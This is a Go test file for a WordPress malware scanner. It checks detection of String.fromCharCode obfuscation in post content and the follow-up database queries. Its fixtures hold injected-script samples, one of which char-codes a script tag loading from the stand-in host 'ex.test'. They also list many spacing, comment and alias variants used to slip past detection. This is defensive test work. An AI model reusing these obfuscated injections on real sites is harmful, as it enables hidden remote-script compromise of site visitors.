package checks

import (
	"fmt"
	"strings"
	"testing"
)

// A site's own script may spell out a character WordPress rewrites in post
// content. Hiding any other text, however it is split across calls, is
// obfuscation.
func TestFromCharCodeHidesText(t *testing.T) {
	for _, tc := range []struct {
		content string
		hides   bool
	}{
		{`url = base + String.fromCharCode(38) + "page=2";`, false},
		{`q = String.fromCharCode( 34, 39 ) + String.fromCharCode(0x26) + String.fromCharCode(10);`, false},
		{`STRING.FROMCHARCODE(38)`, false},
		{`String.fromCharCode(104,116,116,112)`, true},
		{`String.fromCharCode(104)+String.fromCharCode(116)+String.fromCharCode(116)`, true},
		{`a=String.fromCharCode(38);b=".workers"+String.fromCharCode(46)+"dev"`, true},
		{`String.fromCharCode(60)+"script"`, true},
		{`String.fromCharCode(c)`, true},
		{`String.fromCharCode(38+1)`, true},
		{`String.fromCharCode(/* x */38)`, true},
		{`String.fromCharCode.apply(null, codes)`, true},
		{`String.fromCharCode(...codes)`, true},
		{`codes.map(String.fromCharCode)`, true},
		{`String.fromCharCode(38`, true},
		{`String.fromCharCode()`, true},
		{`String.fromCharCode(38,)`, true},
		{`string.fromcharcode(104)`, true},
		{`String.fromCharCode(046)`, true},
		{`String.fromCharCode(0o46)`, true},
		{`String.fromCharCode(3_8)`, true},
		{`String.fromCharCode(+38)`, true},
		{`String.fromCharCode(0x-26)`, true},
		{`String.fromCharCode(3e1)`, true},
		{`var s=document.createElement(String.fromCharCode(115,99,114,105,112,116));s.src=String.fromCharCode(47,47,101,120,46,116,101,115,116);document.head.appendChild(s)`, true},
	} {
		if got := fromCharCodeHidesText(tc.content); got != tc.hides {
			t.Errorf("fromCharCodeHidesText(%q) = %t, want %t", tc.content, got, tc.hides)
		}
	}
}

func fromCharCodePatternIndex(t *testing.T) int {
	t.Helper()
	for i, p := range dbMalwarePatterns {
		if p.pattern == "String.fromCharCode" {
			return i
		}
	}
	t.Fatal("no fromCharCode pattern")
	return -1
}

func TestCheckWPPostsReportsOnlyHiddenFromCharCodeText(t *testing.T) {
	idx := fromCharCodePatternIndex(t)
	previous := runMySQLQuery
	runMySQLQuery = func(_ wpDBCreds, query string) []string {
		if !strings.Contains(query, "post_content_filtered") {
			return nil
		}
		return []string{
			fmt.Sprintf("%d\t31\t<script>const u=base+String.fromCharCode(38)+'page=2';fetch(u);ajax(u);const e=document.createElement('img');e.src=u;box.innerHTML='';box.appendChild(e)</script>", idx),
			fmt.Sprintf("%d\t32\t<p onfocus='s.src=String.fromCharCode(47,47,101,120)'>", idx),
		}
	}
	t.Cleanup(func() { runMySQLQuery = previous })

	var got []string
	for _, f := range checkWPPosts("alice", wpDBCreds{dbName: "wp"}, "wp_") {
		if f.Check == "db_post_injection" {
			got = append(got, f.Details)
		}
	}
	if len(got) != 1 || !strings.Contains(got[0], "Affected post IDs: 32") || strings.Contains(got[0], "31") {
		t.Fatalf("findings = %q, want only post 32", got)
	}
}

func TestClassifyMalwareRowIgnoresSpelledOutAmpersand(t *testing.T) {
	if _, _, ok := classifyMalwareRow(`<script>u=a+String.fromCharCode(38)+b</script>`, true); ok {
		t.Fatal("spelled-out ampersand classified as malware")
	}
	if _, desc, ok := classifyMalwareRow(`<script>x=String.fromCharCode(104,116)</script>`, true); !ok || !strings.Contains(desc, "fromCharCode") {
		t.Fatalf("hidden text not classified: ok=%t desc=%q", ok, desc)
	}
}

func TestVerifyDBPostInjectionResolvesSpelledOutAmpersand(t *testing.T) {
	details := "Database: alice_wp\nAffected post IDs: 31\nPattern: String.fromCharCode"
	msg := "WordPress posts contain JavaScript obfuscation (fromCharCode) (account: alice, 1 posts)"
	withWPVerifyDiscovery(t, "alice", "alice_wp", "wp_")
	withRootQuery(t, func(_, query string, _ ...any) ([]string, error) {
		if strings.Contains(query, "LIKE") {
			return []string{"31\t<script>u=a+String.fromCharCode(38)+b</script>\t"}, nil
		}
		return nil, nil
	})
	if res := verifyDBPostInjection(msg, details); !res.Checked || !res.Resolved {
		t.Fatalf("spelled-out ampersand kept the finding open: %+v", res)
	}
}

func TestFromCharCodeMemberLayout(t *testing.T) {
	for _, tc := range []struct {
		body string
		want bool
	}{
		{"String \t.\n fromCharCode(65)", true},
		{"STRING /* comment */ . // comment\u2028 FROMCHARCODE(65)", true},
		{"String . fromCharCode((value))", true},
		{"String?.fromCharCode(65)", true},
		{"const S = String; String.fromCharCode(38); S.fromCharCode(65)", true},
		{"const {fromCharCode} = String; fromCharCode(65)", true},
		{"const {fromCharCode} = String; fromCharCode /* layout */ (65)", true},
		{"((String) /* receiver */ ).fromCharCode(65)", true},
		{"String[`fromCharCode`](65)", true},
		{"String['fromCharCode'](65)", true},
		{"String /* String.fromCharCode(65) */ . fromCharCode(38)", true},
		{"String . fromCharCode(0b1000001)", true},
		{"String . fromCharCode(6_5)", true},
		{"String /* comment */ . fromCharCode(0X26)", false},
		{"String.fromCharCode(38); String . fromCharCode(65)", true},
		{"A reference to fromCharCode in prose.", false},
		{"codec.fromCharCodeList(values)", false},
		{"codec.fromCharCode$cache(values)", false},
		{"const total = $fromCharCode(values)", false},
	} {
		if got := fromCharCodeHidesText(tc.body); got != tc.want {
			t.Errorf("fromCharCodeHidesText(%q) = %t, want %t", tc.body, got, tc.want)
		}
		for _, inPost := range []bool{false, true} {
			if _, _, got := classifyMalwareRow(tc.body, inPost); got != tc.want {
				t.Errorf("classifyMalwareRow(%q, %t) matched = %t, want %t", tc.body, inPost, got, tc.want)
			}
		}
	}
}

func TestFromCharCodeDatabaseCandidates(t *testing.T) {
	for _, col := range []string{"params", "data"} {
		if !strings.Contains(paramsLikeClause(col), "LOWER(CONVERT("+col+" USING latin1)) LIKE '%fromcharcode%'") {
			t.Errorf("CMS candidate query misses formatted calls in %s", col)
		}
	}
	idx := fromCharCodePatternIndex(t)
	old := runMySQLQuery
	t.Cleanup(func() { runMySQLQuery = old })
	pages := 0
	runMySQLQuery = func(_ wpDBCreds, q string) []string {
		if !strings.Contains(q, "post_content_filtered") {
			return nil
		}
		for _, col := range []string{"post_content", "post_content_filtered"} {
			if !strings.Contains(q, "LOWER(CONVERT("+col+" USING latin1)) LIKE '%fromcharcode%'") {
				t.Errorf("WordPress candidate query misses formatted calls in %s", col)
			}
		}
		if !strings.Contains(q, fmt.Sprintf("SELECT %d AS pattern_index, ID, post_content, post_content_filtered FROM wp_posts", idx)) {
			t.Fatal("candidate query must return both post fields separately")
		}
		pages++
		if pages == 1 {
			var rows []string
			// UNION ALL does not promise to return a branch in ID order.
			for i := 20; i > 0; i-- {
				rows = append(rows, fmt.Sprintf("%d\t%d\tString.fromCharCode(38)\t", idx, i))
			}
			return rows
		}
		if pages != 2 || !strings.Contains(q, "ID > 20") || !strings.Contains(q, "ORDER BY ID") {
			t.Fatalf("unexpected continuation query %q", q)
		}
		return []string{fmt.Sprintf("%d\t21\tString.fromCharCode(38)\tString . fromCharCode(65)", idx)}
	}
	got := checkWPPosts("alice", wpDBCreds{dbName: "wp"}, "wp_")
	if len(got) != 1 || !strings.Contains(got[0].Details, "Affected post IDs: 21\nPattern: String.fromCharCode") {
		t.Fatalf("wanted only post 21, got %+v", got)
	}
}

func TestVerifyFromCharCodeBatchFields(t *testing.T) {
	for _, tc := range []struct {
		name, row string
		resolved  bool
	}{
		{"batch escaped benign whitespace", "31\t\t" + `String.fromCharCode(\n38\t)`, true},
		{"separate fields cannot form a benign call", "31\tString.fromCharCode\t(38)", false},
		{"formatted call in filtered content", "31\t\tString . fromCharCode(65)", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			withWPVerifyDiscovery(t, "alice", "alice_wp", "wp_")
			withRootQuery(t, func(_, q string, args ...any) ([]string, error) {
				if !strings.Contains(q, "LIKE") {
					return nil, nil
				}
				for _, col := range []string{"post_content", "post_content_filtered"} {
					if !strings.Contains(q, "LOWER(CONVERT("+col+" USING latin1)) LIKE ?") {
						t.Errorf("recheck query misses formatted calls in %s", col)
					}
				}
				if len(args) != 3 || args[1] != "%fromcharcode%" || args[2] != args[1] {
					t.Errorf("wrong candidate arguments %v", args)
				}
				return []string{tc.row}, nil
			})
			got := verifyDBPostInjection("(account: alice, 1 posts)", "Database: alice_wp\nPattern: String.fromCharCode")
			if !got.Checked || got.Resolved != tc.resolved {
				t.Fatalf("got %+v, want resolved=%t", got, tc.resolved)
			}
		})
	}
}
